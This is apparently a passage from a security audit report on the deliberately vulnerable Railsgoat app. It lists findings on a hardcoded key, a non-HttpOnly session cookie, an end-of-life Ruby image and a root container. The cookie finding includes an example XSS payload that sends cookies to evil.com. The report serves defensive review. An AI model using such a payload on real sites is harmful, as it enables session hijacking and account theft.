- **Explanation**: A cryptographic key is hardcoded as a constant in the source code and committed to the repository. Any attacker or insider with access to the codebase (e.g., via a public repository, leaked source, CI logs, or version history) obtains the key, which is then used for cryptographic operations elsewhere in the application. Even though this constant is only defined when `Rails.env.production?` is false, the production branch is left empty, so a misconfiguration (e.g., `RAILS_ENV` not set to `production` on a deployed staging/production host, which is a common deployment mistake) silently falls back to this publicly-committed key, allowing an attacker to forge tokens, decrypt sensitive data, or bypass integrity checks that rely on `KEY`. The fix is to never commit keys — derive the value exclusively from a secure secret store or environment variable and fail loudly if it is missing.

## config/initializers/session_store.rb

### [MEDIUM] Session Cookie Without HttpOnly Flag Enables Theft via XSS
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store is configured with `httponly: false`, which explicitly instructs the browser to allow client-side JavaScript to read the `_railsgoat_session` cookie via `document.cookie`. If any XSS vulnerability exists anywhere in the application (Railsgoat is a deliberately vulnerable app with multiple injection points), an attacker can exfiltrate the session cookie with a simple payload such as `<script>fetch('//evil.com/?c='+document.cookie)</script>` and hijack the victim's authenticated session without needing the user's credentials. The HttpOnly flag is a standard defense-in-depth control that blocks exactly this attack path; there is no legitimate reason for the application's session cookie to be readable by JavaScript. Removing `httponly: false` (HttpOnly is the default) restores the protection.

## openshift-configs/Dockerfile

### [MEDIUM] End-of-life base image with known unpatched vulnerabilities
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: The image is pinned to Ruby 2.6.5, which reached end-of-life in April 2022 and no longer receives security patches. It is affected by numerous published CVEs (e.g., CVE-2022-28739, a buffer over-read in URI parsing exploitable for DoS, and CVE-2021-41817, a regular-expression DoS in date parsing). Any application code running on this interpreter inherits these unpatched weaknesses. An attacker who can reach any code path that processes attacker-controlled strings/URIs/dates can exploit the known interpreter bugs for denial of service or memory disclosure. The base image should be upgraded to a currently supported Ruby version.

### [LOW] Container runs as root by default
- **File**: `openshift-configs/Dockerfile:9-10`
- **CWE**: CWE-250
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile prepares group-writable permissions for OpenShift's arbitrary-UID SCC (hence the `chgrp 0`), but never declares a `USER` directive. When this image is deployed outside OpenShift (plain Docker, Docker Compose, CI, other Kubernetes clusters without a restricted SCC), the application runs as `root`, so any code-execution or file-write bug in the app grants full root privileges inside the container, facilitating container escape chains and tampering with mounted volumes. Add an explicit `USER` (e.g., `USER 1001`) so the image defaults to an unprivileged user regardless of runtime.
